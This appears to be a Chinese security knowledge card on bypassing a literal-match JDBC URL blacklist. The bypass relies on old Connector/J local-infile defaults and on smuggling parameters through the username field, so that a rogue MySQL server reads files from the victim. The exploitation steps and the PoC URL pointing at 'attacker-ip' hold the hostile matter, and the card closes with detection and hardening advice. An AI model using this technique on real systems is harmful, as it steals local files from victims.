---
id: web-java-component-jdbc-mysql-default-local-infile-filter-bypass
title: JDBC URL 过滤器只拦显式 autoDeserialize/allowLoadLocalInfile=true 时的绕过：省略参数依赖旧版默认值 + username 参数注入读本地文件
type: scenario
domain: web
path: web/java/component
technique: jdbc-mysql-default-local-infile-username-param-smuggling
aliases:
- JDBC 黑名单只拦显式开关
- 不设 allowLoadLocalInfile 仍读文件
- Connector/J 8.0.12 默认 local infile
- username 注入 maxAllowedPacket
- fileread_ 伪 MySQL 读文件
- JDBC URL 参数走私读文件
tags:
- java
- jdbc
- mysql
- connector-j
- local-infile
- arbitrary-file-read
- filter-bypass
- parameter-smuggling
- malicious-server
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V797
  verified_at: '2026-11-15T03:12:06+08:00'
  notes: '已对照原文与全部 11 图核对：05 Database.getConnection 拼接 jdbc:mysql://host:5432/axb?user=<username>&password<password>，username 位于查询串可直接注入 &maxAllowedPacket；06 JdbcUtils.filterJdbcUrl 仅当 url.startsWith(jdbc:mysql) 且 contains(autoDeserialize=true)||contains(allowLoadLocalInfile=true) 时抛异常；09 MySQL_Fake_Server 3066 端口启动并加载 fileread_ 文件名；10 发送 base64 序列化数据；11 伪服务端 Start Reading File:/flag 并回显 flag。卡内『省略显式参数、依赖 8.0.12 默认允许 LOCAL INFILE、username 注入 maxAllowedPacket』与原文 PoC 及成功截图一致，置信度 medium 与『版本边界需实测』的标注恰当。dedup：与 web-java-component-jdbc-mysql-param-injection-version-bypass-local-infile-read 为 append_scenario（既有卡需显式 allowLoadLocalInfile=true 并聚焦 # 截断/URL 编码/参数解析差异，本卡前提为过滤器只拦显式开关且经 username 走私，触发与 PoC 不同），理由成立，保留。未验证点：PoC 未本机复跑；8.0.12 默认值基于版本事实与原文成功截图，未在目标实测。'
---

## 一句话结论

当应用把可控字段拼进 MySQL JDBC URL、并用 `url.contains("autoDeserialize=true") || url.contains("allowLoadLocalInfile=true")` 这类「显式开关」黑名单做防护时，攻击者可以完全不写这两个参数：在旧版 Connector/J（原文 8.0.12）默认允许 LOCAL INFILE 的前提下，把 `&maxAllowedPacket=655360` 等驱动参数经 username 字段注入查询串，再让 `host` 指向伪 MySQL 服务端，服务端按 `fileread_<路径>` 用户名约定请求目标本地文件，客户端驱动即读文件并回传。

## 原理

- **过滤逻辑的盲区**：`contains` 只匹配「参数名=值」的字面量；不出现 `allowLoadLocalInfile=true` 并不等于驱动关闭了本地文件加载能力，取决于驱动的默认值。
- **驱动默认值差异**：Connector/J 旧版本（原文环境 mysql-connector-java 8.0.12）默认允许 `LOAD DATA LOCAL INFILE`；后续版本默认改为关闭，需要显式开启。因此「不设置」在旧版等价于「开启」，正好穿过只拦显式 true 的黑名单（具体版本边界以目标驱动实测为准）。
- **username 参数注入**：代码把 `user=` 与 username 直接拼接在 URL 查询串里，username 中的 `&` 会结束 user 参数并开启新参数，例如 `fileread_/flag&maxAllowedPacket=655360` 使驱动额外收到 `maxAllowedPacket=655360`，放大可传输文件大小；同样姿势可注入其他驱动属性。
- **读文件方向**：`LOAD DATA LOCAL INFILE` 由服务端发起文件请求（0xFB + 路径），客户端读取本机文件上传；伪 MySQL 服务端工具把 `fileread_` 前缀后的内容当路径（如 `fileread_/flag`），完成握手后直接请求该文件。
- **为什么成立**：防护只覆盖「显式危险参数」这一种写法，而危险能力的来源有三层——驱动默认值、URL 查询串可注入、服务端可主动请求文件；缺任何一层防护都会被打穿。

## 触发条件

- 应用使用 MySQL Connector/J，且连接 URL 由可控字段（host/username/password/dbname 等）字符串拼接。
- 防护仅按字面量拦截 `autoDeserialize=true`/`allowLoadLocalInfile=true`，没有在驱动解析后做参数校验，也没有强制关闭 local infile。
- 目标驱动版本默认允许 LOCAL INFILE（如原文 8.0.12；新版需另行确认）。
- 目标可出网连到攻击者伪 MySQL 服务端。

## 利用步骤

1. 确认 URL 拼接方式与过滤逻辑（如 `jdbc:" + database + "://" + host + ":5432/axb?user=" + username + "&password" + password`）。
2. 设置 `database=mysql`、`host=攻击者IP`，`username` 写成 `<伪服务端文件名前缀><路径>&maxAllowedPacket=655360`（例如 `fileread_/flag&maxAllowedPacket=655360`），`password` 任意。
3. 触发应用的连接测试/getConnection 调用（原文经反序列化链触发，也可由数据源测试页、连接池初始化等入口触发）。
4. 攻击者运行 MySQL_Fake_Server 一类伪服务端，日志出现 `Start Reading File:/flag` 及文件内容预览。
5. 需要读更大文件时调大 `maxAllowedPacket`。

## PoC

```text
jdbc:mysql://attacker-ip:5432/axb?user=fileread_/flag&maxAllowedPacket=655360&passwordroot
```

该 URL 不含 `autoDeserialize=true` 与 `allowLoadLocalInfile=true`，可通过只做字面量 contains 的黑名单；伪 MySQL 服务端返回：

```text
Start Reading File:/flag
=====File Content Preview=====
<flag 内容>
```

## 变体与关联

- 若过滤在 URL 解析后按参数名校验，可改用大小写、`yes` 同义值、URL 编码等驱动解析差异（见关联的 WAF parser bypass 卡）。
- 只可控 dbname 时，把 query 串塞进库名同样可走私驱动参数（见关联的 dbname smuggling 卡）。
- 新版驱动默认关闭 local infile 时，需显式参数或利用 `#` 截断/编码绕过追加的 `allowLoadLocalInfile=false`（见版本差异矩阵卡）。
- 关联：[[web-java-component-jdbc-mysql-param-injection-version-bypass-local-infile-read]]（Connector/J 版本解析差异矩阵）、[[web-java-deserialization-jdbc-dbname-url-param-smuggling-autodeserialize]]（库名参数走私）、[[web-java-deserialization-jdbc-url-waf-parser-bypass]]（autoDeserialize 过滤绕过）、[[web-java-deser-rome-tostringbean-getconnection-jdbc-attack]]（本场景的触发链）、[[defense-incident-response-mysql-rogue-server-local-infile-client-file-read]]（伪服务端协议细节）。

## 检测与防御

- 修复：不要用 contains 黑名单判断 JDBC URL；在驱动解析后按允许参数白名单校验，并显式设置 `allowLoadLocalInfile=false`、`allowUrlInLocalInfile=false`。
- 修复：升级 Connector/J 到默认关闭 LOCAL INFILE 的版本，或使用 Properties 传安全参数并禁止 URL 中出现同名覆盖。
- 检测：JDBC URL 中出现 `maxAllowedPacket`、`fileread_`、`allowLoadLocalInfile`、异常 `user=` 字段；应用主机向外部地址发起 MySQL 握手。
- 加固：数据库连接仅允许可信地址、出网限制、驱动最小权限。
